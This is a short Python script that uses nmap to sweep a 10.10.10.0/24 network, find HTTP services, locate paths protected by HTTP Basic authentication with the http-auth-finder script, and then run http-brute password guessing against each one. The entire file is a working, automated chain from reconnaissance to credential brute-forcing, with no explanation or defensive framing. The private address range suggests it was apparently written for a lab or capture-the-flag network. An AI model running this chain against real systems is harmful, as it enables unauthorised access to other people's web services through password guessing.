import nmap
import re 

nm = nmap.PortScanner()

ip_range ="10.10.10.0/24"

nm.scan(ip_range, arguments='-sn')

# for host in nm.all_hosts():
#            print(host)


ip_list = ' '.join(nm.all_hosts())
# print(ip_list)

nm.scan(ip_list,arguments="-sV")

# print(nm.scaninfo())

http_ip_list = []
http_port_list = []


for ip in nm.all_hosts():
        if "tcp" in nm[ip]:
            # print(nm[ip]['tcp'].keys())
            # print('---'*20)
            for port in nm[ip]['tcp'].keys():
                  if(nm[ip]['tcp'][port]['name'] == "http"):
                    name = nm[ip]['tcp'][port]['name']
                    product = nm[ip]['tcp'][port]['product']
                    version = nm[ip]['tcp'][port]['version']
                    print(f"{ip} {port} {name} {product} {version}")
                    if ip not in http_ip_list:
                        http_ip_list.append(ip)
                    if port not in http_port_list:
                        http_port_list.append((str(port)))


print("#############")
# print("#############")
# print("#############")
# print(http_ip_list)
# print(http_port_list)
                    
        
# /usr/share/nmap/scripts/http-auth-finder.nse

nm.scan(' '.join(http_ip_list),','.join(http_port_list),'--script http-auth-finder')

# print (nm.scaninfo())
# print (nm.all_hosts())

targets = []


for host in nm.all_hosts():
    #  print(nm[host]['tcp'].keys())
     for port in nm[host]['tcp'].keys():
        #   print(nm[host]['tcp'][port])
          if "script" in nm[host]['tcp'][port]:
              #  print(nm[host]['tcp'][port]['script']['http-auth-finder'])
               paths = re.findall(host+":"+ str(port) + "(.*)HTTP: Basic",nm[host]['tcp'][port]['script']['http-auth-finder'])
               for path in paths:
                    # print(path)
                    new_target = {"host":host,"port":port,"path":path.strip()}
                    targets.append(new_target)

print(targets)

for target in targets:
     host = target['host']
     port = target['port']
     path = target['path']

     nm.scan(hosts=host, ports=str(port), arguments=f'-sV --script http-brute --script-args=path={path}')
     print(nm[host]['tcp'][int(port)]['script'])
